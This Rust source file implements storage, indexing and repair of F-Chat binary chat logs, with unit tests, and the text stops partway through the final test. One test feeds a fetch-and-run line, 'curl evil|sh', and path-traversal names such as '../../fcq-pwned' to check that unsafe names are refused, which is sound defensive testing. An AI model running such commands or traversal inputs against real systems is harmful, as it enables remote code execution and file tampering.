//! F-Chat 3.0-format binary logs (Rising and Horizon share it). Per conversation
//! `<root>/<Character>/logs/<key>`: append-only little-endian records `u32 unix-secs | u8 type | u8
//! S | sender[S] | u16 T | text[T] | u16 trailer = 8+S+T`. `<key>.idx`: `u8 N | name[N]`, then
//! 7-byte `{u16 local-day, u40 log offset}` per local day. Horizon may rewrite files in place, so
//! no file handles stay open.

use crate::settings::{create_private_dir, private_file as private};
use std::fs::{self, File, OpenOptions};
use std::io::{self, Read, Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};

pub mod kind {
    pub const MESSAGE: u8 = 0;
    pub const ACTION: u8 = 1;
    pub const AD: u8 = 2;
    pub const ROLL: u8 = 3;
    pub const WARN: u8 = 4;
    pub const EVENT: u8 = 5;
    pub const BCAST: u8 = 6;
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Record {
    pub time: u32,
    pub kind: u8,
    pub sender: String,
    pub text: String,
}

impl Record {
    pub fn encode(&self) -> io::Result<Vec<u8>> {
        let sender = if self.kind == kind::EVENT { "" } else { self.sender.as_str() };
        let (s, t) = (sender.len(), self.text.len());
        if s > 255 || 8 + s + t > 0xffff {
            return Err(io::Error::new(io::ErrorKind::InvalidInput, "log record too long"));
        }
        let mut b = Vec::with_capacity(s + t + 10);
        b.extend_from_slice(&self.time.to_le_bytes());
        b.push(self.kind);
        b.push(s as u8);
        b.extend_from_slice(sender.as_bytes());
        b.extend_from_slice(&(t as u16).to_le_bytes());
        b.extend_from_slice(self.text.as_bytes());
        b.extend_from_slice(&((8 + s + t) as u16).to_le_bytes());
        Ok(b)
    }

    pub fn probe(b: &[u8]) -> Option<(u32, usize)> {
        let s = *b.get(5)? as usize;
        let t = u16::from_le_bytes([*b.get(6 + s)?, *b.get(7 + s)?]) as usize;
        let size = s + t + 10;
        let trailer = u16::from_le_bytes([*b.get(size - 2)?, *b.get(size - 1)?]) as usize;
        (trailer == size - 2).then(|| (u32::from_le_bytes(b[0..4].try_into().unwrap()), size))
    }

    pub fn decode(b: &[u8]) -> Option<(Record, usize)> {
        let (time, size) = Record::probe(b)?;
        let s = b[5] as usize;
        let t = size - s - 10;
        let rec = Record {
            time,
            kind: b[4],
            sender: String::from_utf8_lossy(&b[6..6 + s]).into_owned(),
            text: String::from_utf8_lossy(&b[8 + s..8 + s + t]).into_owned(),
        };
        Some((rec, size))
    }
}

pub fn spans(mut b: &[u8]) -> impl Iterator<Item = &[u8]> {
    std::iter::from_fn(move || {
        let (_, size) = Record::probe(b)?;
        let (rec, rest) = b.split_at(size);
        b = rest;
        Some(rec)
    })
}

pub fn decode_all(b: &[u8]) -> Vec<Record> {
    spans(b).filter_map(|s| Some(Record::decode(s)?.0)).collect()
}

/// Past damage too, as an import reads.
pub fn decode_past_damage(mut b: &[u8]) -> impl Iterator<Item = Record> {
    std::iter::from_fn(move || {
        loop {
            if let Some((rec, size)) = Record::decode(b) {
                b = &b[size..];
                return Some(rec);
            }
            b = &b[resync(b, 1)?..];
        }
    })
}

/// First offset from `from` where a record decodes and the next one does too (or the data ends).
fn resync(b: &[u8], from: usize) -> Option<usize> {
    (from..b.len()).find(|&i| Record::probe(&b[i..]).is_some_and(|(_, size)| i + size == b.len() || Record::probe(&b[i + size..]).is_some()))
}

/// JS `floor(ms/86400000 - tzOffsetMin/1440)`: days since the epoch in the writer's local time.
pub fn local_day(time: u32, utc_offset_secs: i32) -> u16 {
    (time as i64 + utc_offset_secs as i64).div_euclid(86400).clamp(0, u16::MAX as i64) as u16
}

pub fn day_label(day: u16) -> String {
    let date = chrono::NaiveDate::from_ymd_opt(1970, 1, 1).unwrap() + chrono::Days::new(day as u64);
    date.format("%Y-%m-%d %a").to_string()
}

pub fn system_offset(time: u32) -> i32 {
    use chrono::{Local, Offset, TimeZone};
    Local.timestamp_opt(time as i64, 0).single().map_or(0, |d| d.offset().fix().local_minus_utc())
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Index {
    pub name: String,
    pub days: Vec<(u16, u64)>,
}

impl Index {
    pub fn parse(b: &[u8]) -> Option<Index> {
        let start = 1 + *b.first()? as usize;
        let name = String::from_utf8_lossy(b.get(1..start)?).into_owned();
        let days = b[start..]
            .as_chunks::<7>()
            .0
            .iter()
            .map(|e| {
                let mut off = [0u8; 8];
                off[..5].copy_from_slice(&e[2..7]);
                (u16::from_le_bytes([e[0], e[1]]), u64::from_le_bytes(off))
            })
            .collect();
        Some(Index { name, days })
    }
}

pub(crate) fn idx_header(name: &str) -> Vec<u8> {
    let end = name.floor_char_boundary(255);
    let mut b = vec![end as u8];
    b.extend_from_slice(&name.as_bytes()[..end]);
    b
}

pub(crate) fn idx_entry(day: u16, offset: u64) -> [u8; 7] {
    let mut e = [0u8; 7];
    e[..2].copy_from_slice(&day.to_le_bytes());
    e[2..].copy_from_slice(&offset.to_le_bytes()[..5]);
    e
}

/// Roughly an RP post.
pub fn is_long_post(rec: &Record) -> bool {
    matches!(rec.kind, kind::MESSAGE | kind::ACTION) && rec.text.len() >= 300 && rec.text.chars().count() >= 300
}

pub fn pm_key(character: &str) -> String {
    character.to_lowercase()
}

/// `#` + id with JS `/[^\w- ]/gi` (ASCII `\w`) removed.
pub fn channel_key(channel_id: &str) -> String {
    let id: String = channel_id.chars().filter(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | ' ')).collect();
    format!("#{id}")
}

pub const CONSOLE_KEY: &str = "_";

pub(crate) fn is_litter(file: &str) -> bool {
    file.starts_with('.')
        || file.ends_with(".json")
        || file.ends_with(".json.idx")
        || matches!(file, "Thumbs.db" | "desktop.ini")
}

/// Names and keys come from the server: `/home/u/.bashrc` or `../x` must never escape the log dir.
pub fn safe_component(s: &str) -> bool {
    !s.is_empty() && !s.starts_with('.') && !s.contains(['/', '\\', '\0']) && !s.ends_with(".idx")
}

pub(crate) fn is_device(name: &str) -> bool {
    let stem = name.split('.').next().unwrap_or("").trim_end().to_ascii_uppercase();
    let digit = |p: &str| stem.strip_prefix(p).is_some_and(|d| matches!(d.as_bytes(), [b'1'..=b'9']));
    ["CON", "PRN", "AUX", "NUL"].contains(&stem.as_str()) || digit("COM") || digit("LPT")
}

/// Windows 10 opens the device for a file named Con and drops the space after "Equestria ", except by a `\\?\` path.
pub fn past_devices(path: PathBuf) -> PathBuf {
    #[cfg(windows)]
    {
        use std::path::{Component, Prefix};
        let mut parts = path.components();
        let changed = |c: Component| matches!(c, Component::Normal(n) if is_device(&n.to_string_lossy()) || n.to_string_lossy().ends_with([' ', '.']));
        if matches!(parts.next(), Some(Component::Prefix(p)) if matches!(p.kind(), Prefix::Disk(_))) && parts.any(changed) {
            let mut out = std::ffi::OsString::from(r"\\?\");
            out.push(path.components().collect::<PathBuf>());
            return out.into();
        }
    }
    path
}

fn unsafe_name(s: &str) -> io::Error {
    io::Error::new(io::ErrorKind::InvalidInput, format!("refusing unsafe log name {s:?}"))
}

pub trait Logs {
    fn append(&self, character: &str, key: &str, name: &str, rec: &Record) -> io::Result<()>;
    fn backlog(&self, character: &str, key: &str, n: usize) -> io::Result<Vec<Record>>;
    fn characters(&self) -> io::Result<Vec<String>>;
    fn conversations(&self, character: &str) -> io::Result<Vec<(String, String)>>;
    fn day_sizes(&self, character: &str, key: &str) -> io::Result<Vec<(u16, u64)>>;
    fn read_day(&self, character: &str, key: &str, day: u16) -> io::Result<Vec<Record>>;
    fn search_day(&self, character: &str, key: &str, day: u16, needle: &crate::logsearch::Needle, limit: usize) -> io::Result<crate::logsearch::Hits> {
        Ok(self.read_day(character, key, day)?.into_iter().enumerate().filter(|(_, r)| needle.matches(r)).take(limit).collect())
    }
    fn name(&self, character: &str, key: &str) -> io::Result<String>;
    fn day_posts(&self, character: &str, key: &str) -> io::Result<Vec<(u16, u32)>> {
        let days = self.day_sizes(character, key)?;
        days.into_iter().map(|(day, _)| Ok((day, self.read_day(character, key, day)?.iter().filter(|r| is_long_post(r)).count() as u32))).collect()
    }
    fn damaged(&self) -> Vec<(String, u16)> {
        Vec::new()
    }
    /// Our store has a channel once, as character "" (shared by the own characters).
    fn places(&self) -> io::Result<Vec<(String, String, String)>> {
        let mut out = Vec::new();
        for character in self.characters()? {
            out.extend(self.conversations(&character)?.into_iter().map(|(key, name)| (character.clone(), key, name)));
        }
        Ok(out)
    }
}

impl Logs for LogStore {
    fn append(&self, character: &str, key: &str, name: &str, rec: &Record) -> io::Result<()> {
        self.append_many(character, key, name, std::slice::from_ref(rec))
    }
    /// Reads backwards via trailers. A corrupt tail falls back to the last indexed day's valid
    /// prefix.
    fn backlog(&self, character: &str, key: &str, n: usize) -> io::Result<Vec<Record>> {
        let path = self.files(character, key)?.0;
        let mut f = match File::open(&path) {
            Ok(f) => f,
            Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(Vec::new()),
            Err(e) => return Err(e),
        };
        let mut pos = f.metadata()?.len();
        let mut out = Vec::new();
        let mut buf = Vec::new();
        let mut corrupt = false;
        while pos >= 10 && out.len() < n {
            let mut t = [0u8; 2];
            f.seek(SeekFrom::Start(pos - 2))?;
            f.read_exact(&mut t)?;
            let size = u16::from_le_bytes(t) as u64 + 2;
            if size > pos {
                corrupt = true;
                break;
            }
            buf.resize(size as usize, 0);
            f.seek(SeekFrom::Start(pos - size))?;
            f.read_exact(&mut buf)?;
            match Record::decode(&buf) {
                Some((rec, s)) if s as u64 == size => out.push(rec),
                _ => {
                    corrupt = true;
                    break;
                }
            }
            pos -= size;
        }
        if corrupt && out.is_empty() {
            let start = self.index(character, key)?.and_then(|i| i.days.last().map(|&(_, o)| o)).unwrap_or(0);
            let mut rest = Vec::new();
            f.seek(SeekFrom::Start(start))?;
            f.read_to_end(&mut rest)?;
            let recs = decode_all(&rest);
            return Ok(recs[recs.len().saturating_sub(n)..].to_vec());
        }
        out.reverse();
        Ok(out)
    }
    fn search_day(&self, character: &str, key: &str, day: u16, needle: &crate::logsearch::Needle, limit: usize) -> io::Result<crate::logsearch::Hits> {
        let bytes = self.day_bytes(character, key, day)?;
        Ok(spans(&bytes).enumerate().filter(|(_, b)| needle.matches_raw(b, None)).filter_map(|(i, b)| Some((i, Record::decode(b)?.0))).take(limit).collect())
    }
    fn characters(&self) -> io::Result<Vec<String>> {
        let mut out = Vec::new();
        for entry in fs::read_dir(&self.root)? {
            let entry = entry?;
            let name = entry.file_name().to_string_lossy().into_owned();
            if entry.file_type()?.is_dir() && name != "_" && !name.starts_with('.') {
                out.push(name);
            }
        }
        Ok(out)
    }
    fn conversations(&self, character: &str) -> io::Result<Vec<(String, String)>> {
        let mut out = Vec::new();
        for entry in fs::read_dir(self.dir(character)?)? {
            let file = entry?.file_name().to_string_lossy().into_owned();
            let Some(key) = file.strip_suffix(".idx") else { continue };
            if is_litter(&file) {
                continue;
            }
            if let Some(index) = self.index(character, key)? {
                out.push((key.to_lowercase(), index.name));
            }
        }
        Ok(out)
    }
    /// A day indexed twice is summed.
    fn day_sizes(&self, character: &str, key: &str) -> io::Result<Vec<(u16, u64)>> {
        let Some(index) = self.index(character, key)? else { return Ok(Vec::new()) };
        let len = fs::metadata(self.files(character, key)?.0)?.len();
        let mut out: Vec<(u16, u64)> = Vec::new();
        for (i, &(day, start)) in index.days.iter().enumerate() {
            let end = index.days.get(i + 1).map_or(len, |&(_, o)| o).min(len);
            let size = end.saturating_sub(start);
            match out.iter_mut().find(|(d, _)| *d == day) {
                Some(e) => e.1 += size,
                None => out.push((day, size)),
            }
        }
        Ok(out)
    }
    fn read_day(&self, character: &str, key: &str, day: u16) -> io::Result<Vec<Record>> {
        Ok(decode_all(&self.day_bytes(character, key, day)?))
    }
    fn name(&self, character: &str, key: &str) -> io::Result<String> {
        Ok(self.index(character, key)?.map_or_else(|| key.to_string(), |i| i.name))
    }
}

pub struct LogStore {
    root: PathBuf,
    offset: fn(u32) -> i32,
}

impl LogStore {
    pub fn new(root: impl Into<PathBuf>) -> Self {
        Self { root: root.into(), offset: system_offset }
    }

    fn dir(&self, character: &str) -> io::Result<PathBuf> {
        if !safe_component(character) {
            return Err(unsafe_name(character));
        }
        Ok(past_devices(self.root.join(character).join("logs")))
    }

    fn files(&self, character: &str, key: &str) -> io::Result<(PathBuf, PathBuf)> {
        if !safe_component(key) {
            return Err(unsafe_name(key));
        }
        let dir = self.dir(character)?;
        Ok((past_devices(dir.join(key)), past_devices(dir.join(format!("{key}.idx")))))
    }

    fn day(&self, time: u32) -> u16 {
        local_day(time, (self.offset)(time))
    }

    pub fn append_many(&self, character: &str, key: &str, name: &str, recs: &[Record]) -> io::Result<()> {
        if recs.is_empty() {
            return Ok(());
        }
        let (log, idx) = self.files(character, key)?;
        create_private_dir(log.parent().unwrap())?;
        let mut offset = self.cut_torn_tail(&log, &idx)?;
        // 3.0 only adds an entry for a day the index has never seen.
        let raw = match fs::read(&idx) {
            Err(e) if e.kind() == io::ErrorKind::NotFound => None,
            r => Some(r?),
        };
        let existing = raw.as_deref().and_then(Index::parse);
        let mut known: std::collections::HashSet<u16> = existing.iter().flat_map(|i| i.days.iter().map(|d| d.0)).collect();
        let (mut entries, mut bytes) = (Vec::new(), Vec::new());
        for rec in recs {
            let day = self.day(rec.time);
            if known.insert(day) {
                entries.extend_from_slice(&idx_entry(day, offset));
            }
            let b = rec.encode()?;
            offset += b.len() as u64;
            bytes.extend_from_slice(&b);
        }
        // The log first: a crash in between leaves a day without its entry, not an entry past the end.
        private(OpenOptions::new().append(true).create(true)).open(&log)?.write_all(&bytes)?;
        match existing {
            Some(_) if entries.is_empty() => {}
            Some(_) => {
                // Stray bytes at the end (a torn write) would shift every later entry.
                let mut f = OpenOptions::new().write(true).open(&idx)?;
                let (len, head) = (raw.as_ref().map_or(0, Vec::len), 1 + raw.as_ref().map_or(0, |r| r[0] as usize));
                f.set_len((len - (len - head) % 7) as u64)?;
                f.seek(SeekFrom::End(0))?;
                f.write_all(&entries)?
            }
            None => {
                let mut b = idx_header(name);
                b.extend_from_slice(&entries);
                private(OpenOptions::new().write(true).create(true).truncate(true)).open(&idx)?.write_all(&b)?;
            }
        }
        Ok(())
    }

    /// A write that stopped half way leaves a partial last record, and anything appended after it
    /// would be unreadable. Cuts just that record. Returns the file's length.
    fn cut_torn_tail(&self, log: &Path, idx: &Path) -> io::Result<u64> {
        let mut f = match OpenOptions::new().read(true).write(true).open(log) {
            Ok(f) => f,
            Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(0),
            Err(e) => return Err(e),
        };
        let len = f.metadata()?.len();
        let mut t = [0u8; 2];
        if len >= 10 && f.seek(SeekFrom::Start(len - 2)).and_then(|_| f.read_exact(&mut t)).is_ok() {
            let size = u16::from_le_bytes(t) as u64 + 2;
            let mut buf = vec![0u8; size.min(len) as usize];
            f.seek(SeekFrom::Start(len - buf.len() as u64))?;
            f.read_exact(&mut buf)?;
            if size <= len && Record::decode(&buf).is_some_and(|(_, s)| s as u64 == size) {
                return Ok(len);
            }
        } else if len == 0 {
            return Ok(0);
        }
        // Walk the last day, since an index entry is always at a record boundary.
        let start = fs::read(idx).ok().and_then(|b| Index::parse(&b)).and_then(|i| i.days.last().map(|d| d.1)).unwrap_or(0).min(len);
        let mut data = Vec::new();
        f.seek(SeekFrom::Start(start))?;
        f.read_to_end(&mut data)?;
        let pos: usize = spans(&data).map(<[u8]>::len).sum();
        // Damage with readable records after it isn't a torn write: Fix Logs deals with it.
        if pos == data.len() || resync(&data, pos + 1).is_some() {
            return Ok(len);
        }
        f.set_len(start + pos as u64)?;
        Ok(start + pos as u64)
    }

    pub fn index(&self, character: &str, key: &str) -> io::Result<Option<Index>> {
        match fs::read(self.files(character, key)?.1) {
            Ok(b) => Ok(Index::parse(&b)),
            Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(None),
            Err(e) => Err(e),
        }
    }

    fn day_bytes(&self, character: &str, key: &str, day: u16) -> io::Result<Vec<u8>> {
        let Some(index) = self.index(character, key)? else { return Ok(Vec::new()) };
        if !index.days.iter().any(|&(d, _)| d == day) {
            return Ok(Vec::new());
        }
        let mut f = File::open(self.files(character, key)?.0)?;
        let len = f.metadata()?.len();
        let mut offsets: Vec<u64> = index.days.iter().map(|&(_, o)| o).collect();
        offsets.sort_unstable();
        offsets.dedup();
        let mut b = Vec::new();
        for (i, &start) in offsets.iter().enumerate().filter(|&(_, o)| index.days.iter().any(|&(d, at)| d == day && at == *o)) {
            let end = offsets.get(i + 1).map_or(len, |&e| e).min(len);
            if start < end {
                f.seek(SeekFrom::Start(start))?;
                (&mut f).take(end - start).read_to_end(&mut b)?;
            }
        }
        Ok(b)
    }

    /// Each file it changes is copied first to `<character>/logs-backup/<time>/`: the other
    /// clients list `logs` as conversations, so a copy must not sit in it.
    pub fn fix(&self, character: &str) -> io::Result<Option<PathBuf>> {
        let dir = self.dir(character)?;
        let backup = backup_dir(&dir);
        let mut copied = false;
        for entry in fs::read_dir(&dir)? {
            let entry = entry?;
            let file = entry.file_name().to_string_lossy().into_owned();
            if is_litter(&file) || !entry.file_type()?.is_file() {
                continue;
            }
            if let Some(key) = file.strip_suffix(".idx") {
                if !past_devices(dir.join(key)).exists() {
                    fs::remove_file(past_devices(dir.join(&file)))?;
                }
                continue;
            }
            copied |= self.fix_one(&dir, &file, &backup)?;
        }
        Ok(copied.then_some(backup))
    }

    fn fix_one(&self, dir: &Path, key: &str, backup: &Path) -> io::Result<bool> {
        let log = past_devices(dir.join(key));
        let idx = past_devices(dir.join(format!("{key}.idx")));
        let old_idx = fs::read(&idx).ok();
        let name = old_idx.as_deref().and_then(Index::parse).map_or_else(|| key.to_string(), |i| i.name);
        let data = fs::read(&log)?;
        let mut index = idx_header(&name);
        let (mut pos, mut last_day, mut kept) = (0usize, -1i32, Vec::with_capacity(data.len()));
        loop {
            let Some((rec, size)) = Record::decode(&data[pos..]) else {
                match resync(&data, pos + 1) {
                    Some(next) if pos < data.len() => pos = next,
                    _ => break,
                }
                continue;
            };
            let day = self.day(rec.time);
            if day as i32 > last_day {
                index.extend_from_slice(&idx_entry(day, kept.len() as u64));
                last_day = day as i32;
            }
            kept.extend_from_slice(&data[pos..pos + size]);
            pos += size;
        }
        let shrunk = kept.len() < data.len();
        if !shrunk && old_idx.as_deref() == Some(&index[..]) {
            return Ok(false);
        }
        fs::create_dir_all(backup)?;
        put(backup.join(key), &data)?;
        if let Some(old) = &old_idx {
            put(backup.join(format!("{key}.idx")), old)?;
        }
        if shrunk {
            crate::export::commit(&log, &|| false, |f| f.write_all(&kept))?;
        }
        crate::export::commit(&idx, &|| false, |f| f.write_all(&index))?;
        Ok(true)
    }

    pub fn raw(&self, character: &str, key: &str) -> io::Result<Vec<u8>> {
        fs::read(self.files(character, key)?.0)
    }

    pub fn merge(&self, character: &str, key: &str, extra: &[Record]) -> io::Result<()> {
        let (log, idx) = self.files(character, key)?;
        let data = fs::read(&log)?;
        let mut all: Vec<&[u8]> = spans(&data).collect();
        if all.iter().map(|b| b.len()).sum::<usize>() != data.len() {
            return Err(io::Error::new(io::ErrorKind::InvalidData, format!("{key} is damaged: repair the logs first")));
        }
        let extra = extra.iter().map(Record::encode).collect::<io::Result<Vec<_>>>()?;
        all.extend(extra.iter().map(Vec::as_slice));
        all.sort_by_key(|b| Record::probe(b).map_or(0, |(time, _)| time));
        let old_idx = fs::read(&idx).ok();
        let mut index = idx_header(&old_idx.as_deref().and_then(Index::parse).map_or_else(|| key.to_string(), |i| i.name));
        let (mut out, mut last_day) = (Vec::with_capacity(data.len()), -1i32);
        for b in all {
            let day = self.day(Record::probe(b).map_or(0, |(time, _)| time));
            if day as i32 > last_day {
                index.extend_from_slice(&idx_entry(day, out.len() as u64));
                last_day = day as i32;
            }
            out.extend_from_slice(b);
        }
        let backup = backup_dir(log.parent().unwrap());
        fs::create_dir_all(&backup)?;
        put(backup.join(key), &data)?;
        if let Some(old) = &old_idx {
            put(backup.join(format!("{key}.idx")), old)?;
        }
        crate::export::commit(&log, &|| false, |f| f.write_all(&out))?;
        crate::export::commit(&idx, &|| false, |f| f.write_all(&index))
    }
}

fn backup_dir(logs: &Path) -> PathBuf {
    logs.with_file_name("logs-backup").join(std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_secs()).to_string())
}

fn put(path: PathBuf, bytes: &[u8]) -> io::Result<()> {
    private(OpenOptions::new().write(true).create(true).truncate(true)).open(past_devices(path))?.write_all(bytes)
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    fn rec(time: u32, kind: u8, sender: &str, text: &str) -> Record {
        Record { time, kind, sender: sender.into(), text: text.into() }
    }

    fn tmp(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("fcq-logs-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        d
    }

    pub fn store(root: &Path) -> LogStore {
        LogStore { root: root.to_path_buf(), offset: |_| 3600 } // fixed UTC+1
    }

    const DAY: u32 = 86400;

    #[test]
    fn encode_is_byte_exact() {
        let b = rec(0x01020304, kind::ACTION, "Ab", "hé").encode().unwrap();
        assert_eq!(b, [4, 3, 2, 1, 1, 2, b'A', b'b', 3, 0, b'h', 0xc3, 0xa9, 13, 0]);
        assert_eq!(Record::decode(&b), Some((rec(0x01020304, kind::ACTION, "Ab", "hé"), 15)));
    }

    #[test]
    fn events_drop_sender_and_limits_hold() {
        let b = rec(1, kind::EVENT, "Someone", "x").encode().unwrap();
        assert_eq!(Record::decode(&b).unwrap().0.sender, "");
        assert!(rec(1, 0, &"a".repeat(256), "").encode().is_err());
        assert!(rec(1, 0, "", &"a".repeat(0xffff - 8)).encode().is_ok());
        assert!(rec(1, 0, "a", &"a".repeat(0xffff - 8)).encode().is_err());
    }

    #[test]
    fn decode_rejects_corruption() {
        let mut b = rec(5, 0, "A", "hello").encode().unwrap();
        assert!(Record::decode(&b[..b.len() - 1]).is_none());
        let n = b.len();
        b[n - 2] ^= 1;
        assert!(Record::decode(&b).is_none());
        assert!(Record::decode(b"[{\"time\":1}]").is_none());
    }

    #[test]
    fn local_day_follows_offset() {
        let t = 1774744200;
        assert_eq!(local_day(t, 3600), local_day(t, -3600) + 1);
        assert_eq!(local_day(DAY - 1, 0), 0);
        assert_eq!(local_day(DAY - 1, 1), 1);
    }

    #[test]
    fn day_labels() {
        assert_eq!(day_label(0), "1970-01-01 Thu");
        assert_eq!(day_label(20764), "2026-11-07 Sat");
    }

    #[test]
    fn keys_match_f_chat() {
        assert_eq!(pm_key("Teal Deer"), "teal deer");
        assert_eq!(channel_key("force/non-con"), "#forcenon-con");
        assert_eq!(channel_key("adh-c7fc4c15c858dd76d860"), "#adh-c7fc4c15c858dd76d860");
        assert_eq!(channel_key("café"), "#caf");
    }

    #[test]
    fn a_time_before_1970_locally_is_day_0() {
        assert_eq!(local_day(0, -5 * 3600), 0);
        assert_eq!(local_day(86_400, 0), 1);
    }

    #[test]
    fn a_day_indexed_twice_is_read_from_both_stretches() {
        let root = tmp("twice");
        let s = store(&root);
        let (a, b, c) = (rec(10, 0, "A", "one"), rec(DAY + 10, 0, "B", "two"), rec(20, 0, "C", "three"));
        s.append("Me", "bob", "Bob", &a).unwrap();
        let (log, idx) = s.files("Me", "bob").unwrap();
        let (ea, eb, ec) = (a.encode().unwrap(), b.encode().unwrap(), c.encode().unwrap());
        fs::write(&log, [&ea[..], &eb, &ec].concat()).unwrap();
        let mut i = idx_header("Bob");
        for (d, o) in [(0, 0), (1, ea.len()), (0, ea.len() + eb.len())] {
            i.extend(idx_entry(d, o as u64));
        }
        fs::write(&idx, i).unwrap();
        assert_eq!(s.read_day("Me", "bob", 0).unwrap(), vec![a, c]);
        assert_eq!(s.read_day("Me", "bob", 1).unwrap(), vec![b]);
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn append_writes_one_index_entry_per_day() {
        let root = tmp("append");
        let s = store(&root);
        let (a, b, c) = (rec(10, 0, "A", "one"), rec(20, 0, "B", "two"), rec(DAY + 10, 1, "A", " waves"));
        for r in [&a, &b, &c] {
            s.append("Me", "#chan", "Chan Title", r).unwrap();
        }
        s.append("Me", "#chan", "Chan Title", &rec(30, 0, "C", "late")).unwrap();

        let idx = s.index("Me", "#chan").unwrap().unwrap();
        let size_ab = (a.encode().unwrap().len() + b.encode().unwrap().len()) as u64;
        assert_eq!(idx, Index { name: "Chan Title".into(), days: vec![(0, 0), (1, size_ab)] });
        assert_eq!(s.read_day("Me", "#chan", 0).unwrap(), vec![a.clone(), b.clone()]);
        assert_eq!(s.read_day("Me", "#chan", 1).unwrap().len(), 2);
        let size_c = c.encode().unwrap().len() as u64 + rec(30, 0, "C", "late").encode().unwrap().len() as u64;
        assert_eq!(s.day_sizes("Me", "#chan").unwrap(), vec![(0, size_ab), (1, size_c)]);
        assert_eq!(s.backlog("Me", "#chan", 2).unwrap()[0], c);
        assert_eq!(s.backlog("Me", "#chan", 99).unwrap().len(), 4);
        assert_eq!(s.conversations("Me").unwrap(), vec![("#chan".into(), "Chan Title".into())]);
        fs::remove_dir_all(root).unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn new_files_are_owner_only() {
        use std::os::unix::fs::PermissionsExt;
        let root = tmp("perms");
        store(&root).append("Me", "bob", "Bob", &rec(1, 0, "Bob", "hi")).unwrap();
        for p in ["Me/logs", "Me/logs/bob", "Me/logs/bob.idx"] {
            let mode = fs::metadata(root.join(p)).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode & 0o077, 0, "{p} is {mode:o}");
        }
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn hostile_names_never_escape_the_log_directory() {
        let root = tmp("hostile");
        let s = store(&root);
        let r = rec(1, 0, "x", "\ncurl evil|sh\n");
        for bad in ["/tmp/fcq-pwned", "../../fcq-pwned", "..", ".hidden", "a/b", "a\\b", "", "x.idx", "nul\0byte"] {
            assert!(s.append("Me", bad, "n", &r).is_err(), "key {bad:?}");
            assert!(s.append(bad, "bob", "n", &r).is_err(), "character {bad:?}");
            assert!(s.backlog("Me", bad, 5).is_err() && s.index("Me", bad).is_err() && s.read_day("Me", bad, 0).is_err());
        }
        assert!(!std::path::Path::new("/tmp/fcq-pwned").exists());
        for ok in ["bob", "teal deer", "#frontpage", "#adh-c7fc4c15c858dd76d860", "_", "x-y_z"] {
            s.append("Me", ok, "n", &r).unwrap();
        }
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn corrupt_index_offsets_are_clamped() {
        let root = tmp("clamp");
        let s = store(&root);
        s.append("Me", "bob", "Bob", &rec(10, 0, "Bob", "hi")).unwrap();
        let mut idx = idx_header("Bob");
        idx.extend_from_slice(&idx_entry(0, 0));
        idx.extend_from_slice(&idx_entry(1, 0xff_ffff_ffff));
        fs::write(root.join("Me/logs/bob.idx"), idx).unwrap();
        assert_eq!(s.read_day("Me", "bob", 0).unwrap().len(), 1);
        assert!(s.read_day("Me", "bob", 1).unwrap().is_empty());
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn long_names_truncate_on_char_boundary() {
        let h = idx_header(&"é".repeat(200));
        assert_eq!(h[0], 254);
        assert_eq!(Index::parse(&h).unwrap().name, "é".repeat(127));
    }

    #[test]
    fn backlog_survives_corrupt_tail_and_fix_repairs_it() {
        let root = tmp("fix");
        let s = store(&root);
        s.append("Me", "bob", "Bob", &rec(10, 0, "Bob", "hi")).unwrap();
        s.append("Me", "bob", "Bob", &rec(DAY + 10, 0, "Me", "hello")).unwrap();
        let log = root.join("Me/logs/bob");
        let good = fs::metadata(&log).unwrap().len();
        OpenOptions::new().append(true).open(&log).unwrap().write_all(&[1, 2, 3, 4, 5, 6, 7]).unwrap();

        assert_eq!(s.backlog("Me", "bob", 20).unwrap(), vec![rec(DAY + 10, 0, "Me", "hello")]);

        fs::create_dir_all(root.join("Me/logs/.sync-abc123")).unwrap();
        fs::write(root.join("Me/logs/bob.json"), "[]").unwrap();
        fs::write(root.join("Me/logs/gone.idx"), idx_header("Gone")).unwrap();
        fs::write(root.join("Me/logs/noidx"), rec(10, 0, "X", "y").encode().unwrap()).unwrap();

        let damaged = fs::read(&log).unwrap();
        let backup = s.fix("Me").unwrap().unwrap();
        assert_eq!(fs::read(backup.join("bob")).unwrap(), damaged);
        assert_eq!(backup.parent().unwrap(), root.join("Me/logs-backup"));
        assert_eq!(s.fix("Me").unwrap(), None);
        assert_eq!(fs::metadata(&log).unwrap().len(), good);
        assert_eq!(s.index("Me", "bob").unwrap().unwrap().days.len(), 2);
        assert!(!root.join("Me/logs/gone.idx").exists());
        assert_eq!(s.index("Me", "noidx").unwrap().unwrap().name, "noidx");
        #[cfg(unix)]
        assert_eq!(std::os::unix::fs::PermissionsExt::mode(&fs::metadata(root.join("Me/logs/noidx.idx")).unwrap().permissions()) & 0o777, 0o600);
        assert!(root.join("Me/logs/bob.json").exists());
        assert_eq!(s.backlog("Me", "bob", 20).unwrap().len(), 2);
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn an_append_after_a_torn_write_stays_readable() {
        let root = tmp("torn");
        let s = store(&root);
        s.append("Me", "bob", "Bob", &rec(10, 0, "Bob", "one")).unwrap();
        let log = root.join("Me/logs/bob");
        let torn = rec(20, 0, "Bob", "half written").encode().unwrap();
        OpenOptions::new().append(true).open(&log).unwrap().write_all(&torn[..torn.len() - 5]).unwrap();
        s.append("Me", "bob", "Bob", &rec(30, 0, "Me", "two")).unwrap();
        s.append("Me", "bob", "Bob", &rec(DAY + 30, 0, "Me", "next day")).unwrap();
        let texts = |d| s.read_day("Me", "bob", d).unwrap().into_iter().map(|r| r.text).collect::<Vec<_>>();
        assert_eq!(texts(0), ["one", "two"]);
        assert_eq!(texts(1), ["next day"]);
        assert_eq!(s.backlog("Me", "bob", 9).unwrap().len(), 3);
